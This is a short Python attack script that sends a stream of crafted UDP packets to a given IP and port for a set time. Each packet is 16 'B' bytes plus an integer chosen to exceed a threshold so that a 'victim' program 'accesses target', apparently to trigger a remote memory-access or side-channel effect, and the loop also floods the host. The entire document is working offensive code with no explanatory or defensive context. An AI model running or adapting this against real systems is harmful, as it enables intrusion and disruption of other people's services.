import socket, struct, sys, time
ip=sys.argv[1]; port=int(sys.argv[2]); dur=float(sys.argv[3])
s=socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
pkt=b'B'*16 + struct.pack('<Q', 20000)   # > THRESHOLD -> victim accesses target
t0=time.time(); n=0
while time.time()-t0 < dur:
    s.sendto(pkt,(ip,port)); n+=1
    if n % 200 == 0: time.sleep(0.0005)
print('sent',n)
